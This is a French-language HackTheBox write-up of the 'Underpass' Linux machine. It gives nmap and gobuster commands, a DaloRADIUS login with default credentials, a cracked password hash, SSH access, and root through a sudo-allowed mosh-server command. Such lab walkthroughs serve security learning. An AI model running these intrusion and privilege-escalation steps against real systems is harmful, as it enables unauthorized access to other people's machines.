---
description: >-
  Underpass HackTheBox Easy Linux machine writeup covering UDP enumeration, Default Credentials [DaloRADIUS], password cracking, and privilege escalation via SUDO (mosh-server), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Underpass HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/641" %}

{% hint style="warning" %}
**Skills:**

* UDP Enumeration
* Default Credentials \[DaloRADIUS]
* Password Cracking
* Privilege Escalation via SUDO (mosh-server)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2690).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2691).png" alt="" width="563"><figcaption></figcaption></figure>

### TCP

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.48 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2692).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.48 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2693).png" alt=""><figcaption></figcaption></figure>

### UDP

**Scan des ports UDP les plus utilisés:**

Nous effectuons un scan des 100 ports UDP les plus courants :

```bash
nmap -sU --top-ports 100 --open -vvv -n 10.10.11.48 -oG allPortsUDP
```

<figure><img src="../../../.gitbook/assets/image (860).png" alt=""><figcaption></figcaption></figure>

* Ports identifiés : **161, 1812, 1813**.

<figure><img src="../../../.gitbook/assets/image (862).png" alt=""><figcaption></figcaption></figure>

**Scan de version des services UDP :**\
Nous ciblons les ports identifiés pour obtenir des informations supplémentaires :

```bash
nmap -sUCV -p161,1812,1813 10.10.11.48 -oN targetedUDP
```

<figure><img src="../../../.gitbook/assets/image (864).png" alt=""><figcaption></figcaption></figure>

**Observation initiale :**

* Le domaine **underpass.htb** est découvert.
* Un CMS nommé **DaloRADIUS** est identifié.

## CMS - **DaloRADIUS**

<figure><img src="../../../.gitbook/assets/image (847).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan des répertoires avec Gobuster :**\
Nous explorons les répertoires du site web :

```bash
gobuster dir -u http://underpass.htb/daloradius/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Résultat : un répertoire nommé **`/app`** est découvert.

<figure><img src="../../../.gitbook/assets/image (848).png" alt=""><figcaption></figcaption></figure>

**Énumération des sous-répertoires :**<br>

En explorant **`/app`**, nous trouvons :

```bash
gobuster dir -u http://underpass.htb/daloradius/app/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (849).png" alt=""><figcaption></figcaption></figure>

* Une page de **login pour les utilisateurs**.

<figure><img src="../../../.gitbook/assets/image (850).png" alt=""><figcaption></figcaption></figure>

* Une page de **login pour les opérateurs**.

<figure><img src="../../../.gitbook/assets/image (851).png" alt=""><figcaption></figcaption></figure>

**Accès avec les identifiants par défaut de DaloRADIUS :**\
En testant les identifiants par défaut pour RADIUS :

* **Nom d'utilisateur :** `administrator`
* **Mot de passe :** `radius`\
  Ces identifiants fonctionnent sur le panel des opérateurs.

<figure><img src="../../../.gitbook/assets/image (852).png" alt=""><figcaption></figcaption></figure>

### **Extraction d'informations sensibles:**

Dans la section **Management**, nous trouvons un **nom d'utilisateur** et un **hash de mot de passe** :

* **Utilisateur :** `svcMosh`
* **Hash :** `412DD4759978ACFCC81DEAB01B382403`

<figure><img src="../../../.gitbook/assets/image (853).png" alt=""><figcaption></figcaption></figure>

### **Crackage du mot de passe :**<br>

Nous utilisons **CrackStation** pour décrypter le hash :

{% embed url="https://crackstation.net/" %}

**Mot de passe décrypté :** `underwaterfriends`

<figure><img src="../../../.gitbook/assets/image (854).png" alt=""><figcaption></figcaption></figure>

**Connexion SSH :**\
Avec ces identifiants, nous accédons à la machine via SSH :

```bash
ssh svcMosh@underpass.htb

underwaterfriends
```

<figure><img src="../../../.gitbook/assets/image (855).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### SUDO - Mosh-Server

En vérifiant les permissions avec la commande `sudo -l`, nous découvrons que l'utilisateur **svcMosh** peut exécuter le binaire **mosh-server** avec des privilèges administrateurs sans fournir de mot de passe

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/image (856).png" alt=""><figcaption></figcaption></figure>

> Puisque vous avez la possibilité d'exécuter **mosh-server** en tant que root, vous pouvez exploiter cela pour établir une connexion avec **mosh** en utilisant **sudo** pour exécuter le serveur en tant qu'administrateur.

La commande suivante va permettre d'exécuter **mosh-server** avec des privilèges root, puis d'établir une connexion avec le client **mosh** :

```bash
mosh --server="sudo /usr/bin/mosh-server" localhost
```

Cela va permettre à **mosh** de se connecter au serveur **mosh-server** qui est exécuté en tant que root sur **localhost**. En utilisant cette méthode, vous aurez un accès privilégié à la machine avec des droits d'administrateur.

<figure><img src="../../../.gitbook/assets/image (857).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (859).png" alt="" width="547"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (858).png" alt="" width="522"><figcaption></figcaption></figure>
